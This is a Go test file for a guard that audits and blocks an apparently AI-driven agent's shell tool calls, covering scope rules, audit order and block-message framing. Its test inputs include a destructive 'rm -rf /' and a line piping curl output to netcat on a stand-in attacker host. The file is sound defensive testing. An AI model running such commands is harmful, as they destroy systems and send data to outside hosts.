// SPDX-License-Identifier: AGPL-3.0-or-later

package guard

import (
	"context"
	"encoding/json"
	"strconv"
	"strings"
	"testing"

	"github.com/Autumn-27/norma/hook"
	"github.com/itskaism/kudeta/db"
	"github.com/itskaism/kudeta/intercept"
	"github.com/itskaism/kudeta/scope"
)

func bashInput(t *testing.T, cmd string) json.RawMessage {
	t.Helper()
	b, err := json.Marshal(map[string]string{"command": cmd})
	if err != nil {
		t.Fatal(err)
	}
	return b
}

// Without an interceptor nothing is gated, but every call still reaches the
// audit log.
func TestPreToolUsePassesEverythingAndAudits(t *testing.T) {
	g := New()
	for _, cmd := range []string{
		"curl https://acme.test/",
		"rm -rf /",
		"curl http://a | nc evil.test 4444",
		"ls -la",
	} {
		if blocked, _, _ := g.Hooks().PreToolUse(context.Background(), "Bash", bashInput(t, cmd)); blocked {
			t.Errorf("call %q was blocked without an interceptor", cmd)
		}
	}
	audit := g.Audit()
	if len(audit) != 4 {
		t.Fatalf("audit entries = %d, want 4", len(audit))
	}
	for i, cmd := range []string{
		"curl https://acme.test/",
		"rm -rf /",
		"curl http://a | nc evil.test 4444",
		"ls -la",
	} {
		if audit[i].Tool != "Bash" || audit[i].Action != "allow" || audit[i].Command != cmd {
			t.Errorf("entry %d = %+v", i, audit[i])
		}
		if audit[i].TS == 0 {
			t.Errorf("entry %d has no timestamp", i)
		}
	}
}

// The framing is model-facing; it must stay byte-identical so the agent reads
// a platform decision instead of a target defense.
func TestSystemBlockMessageFraming(t *testing.T) {
	got := systemBlockMessage("<reason>")
	want := "[KUDETA platform control, not target defense] This call was intercepted by the platform. Reason: <reason>. This operation is forbidden."
	if got != want {
		t.Errorf("framing drifted:\n got %q\nwant %q", got, want)
	}
}

// The audit surfaces are copies; mutating them does not touch the guard.
func TestAuditAndAttributionsAreSnapshots(t *testing.T) {
	g := New()
	g.preToolUse(context.Background(), hook.Event{ToolName: "Bash", Input: bashInput(t, "pwd")})
	g.postToolUse(context.Background(), hook.Event{ToolName: "Bash", Result: []byte("403 Forbidden")})

	a := g.Audit()
	a[0].Action = "tampered"
	if g.Audit()[0].Action != "allow" {
		t.Error("Audit returned the internal slice")
	}
	m := g.Attributions()
	m["blocked"] = 99
	if g.Attributions()["blocked"] != 1 {
		t.Error("Attributions returned the internal map")
	}
}

func TestPostToolUseAttribution(t *testing.T) {
	g := New()
	for _, tc := range []struct {
		tool    string
		result  string
		isError bool
		want    string
	}{
		{"Bash", "HTTP 403 Forbidden", false, "blocked"},
		{"Bash", "rate-limit exceeded, retry after 429", false, "blocked"},
		{"Bash", "CAPTCHA required", false, "blocked"},
		{"Bash", "command failed", true, "error"},
		{"Bash", "command failed", false, "ok"},
		{"Read", "HTTP 403", false, ""},
	} {
		g.postToolUse(context.Background(), hook.Event{ToolName: tc.tool, Result: []byte(tc.result), IsError: tc.isError})
	}
	got := g.Attributions()
	if got["blocked"] != 3 || got["error"] != 1 || got["ok"] != 1 {
		t.Fatalf("attributions = %v", got)
	}
	if _, ok := got[""]; ok {
		t.Error("non-Bash tool was classified")
	}
}

func TestAuditRetentionKeepsNewest(t *testing.T) {
	g := New()
	for i := range 2005 {
		g.record("Bash", "allow", "", strconv.Itoa(i))
	}
	audit := g.Audit()
	if len(audit) != 2000 {
		t.Fatalf("retained %d entries, want 2000", len(audit))
	}
	if audit[0].Command != "5" || audit[len(audit)-1].Command != "2004" {
		t.Fatalf("retained window = %q..%q", audit[0].Command, audit[len(audit)-1].Command)
	}
}

// A rule denial must keep the allow entry written before evaluation, so the
// hook order (scope → allow audit → rules) stays observable.
func TestPreToolUseAuditsBeforeRuleEvaluation(t *testing.T) {
	d := openTestDB(t)
	ic := intercept.New(d)
	before, err := ic.GetEnabledTools()
	if err != nil {
		t.Fatal(err)
	}
	if err := ic.SetEnabledTools([]string{"Bash"}); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = ic.SetEnabledTools(before) })

	rule, err := d.CreateInterceptRule("no-pwd", "tool_input", "string", "pwd", "deny", "", 10, true, false, 0, "deny")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = d.DeleteInterceptRule(rule.ID) })

	g := NewWithInterceptor(ic)
	res := g.preToolUse(context.Background(), hook.Event{ToolName: "Bash", Input: bashInput(t, "pwd")})
	if res.Decision != "block" {
		t.Fatalf("rule did not block: %+v", res)
	}
	audit := g.Audit()
	if len(audit) != 2 || audit[0].Action != "allow" || audit[1].Action != "block" {
		t.Fatalf("audit order = %+v", audit)
	}
	if !strings.Contains(audit[1].Reason, "no-pwd") {
		t.Fatalf("block reason lost the rule name: %q", audit[1].Reason)
	}
	if !strings.HasPrefix(res.Message, "[KUDETA platform control") {
		t.Fatalf("block message is not framed: %q", res.Message)
	}
}

// A scope denial happens before rule evaluation and leaves only the block row.
func TestPreToolUseScopeDenialAuditsOnlyBlock(t *testing.T) {
	d := openTestDB(t)
	ic := intercept.New(d)
	before, err := ic.GetEnabledTools()
	if err != nil {
		t.Fatal(err)
	}
	if err := ic.SetEnabledTools([]string{"Bash"}); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = ic.SetEnabledTools(before) })
	rule, err := d.CreateInterceptRule("allow-all", "tool_name", "string", "Bash", "allow", "", 1, true, false, 0, "deny")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = d.DeleteInterceptRule(rule.ID) })

	g := NewWithInterceptor(ic)
	p := compilePolicy(t, "allow *.acme.test\n")
	g.WithScope(func(context.Context) (*scope.Policy, bool) { return p, true })

	res := g.preToolUse(context.Background(), hook.Event{ToolName: "Bash", Input: bashInput(t, "curl https://evil.test")})
	if res.Decision != "block" {
		t.Fatalf("out-of-scope call was not blocked: %+v", res)
	}
	audit := g.Audit()
	if len(audit) != 1 || audit[0].Action != "block" || audit[0].Command != "" {
		t.Fatalf("scope denial audit = %+v", audit)
	}
	if !strings.Contains(audit[0].Reason, "evil.test") || !strings.Contains(audit[0].Reason, "scope ") {
		t.Fatalf("reason does not cite the target and scope: %q", audit[0].Reason)
	}
}

func openTestDB(t *testing.T) *db.DB {
	t.Helper()
	dsn, _, err := db.DSN()
	if err != nil {
		t.Skip("no test database configured")
	}
	d, err := db.Open(dsn)
	if err != nil {
		t.Skipf("test database unavailable: %v", err)
	}
	t.Cleanup(func() { _ = d.Close() })
	return d
}
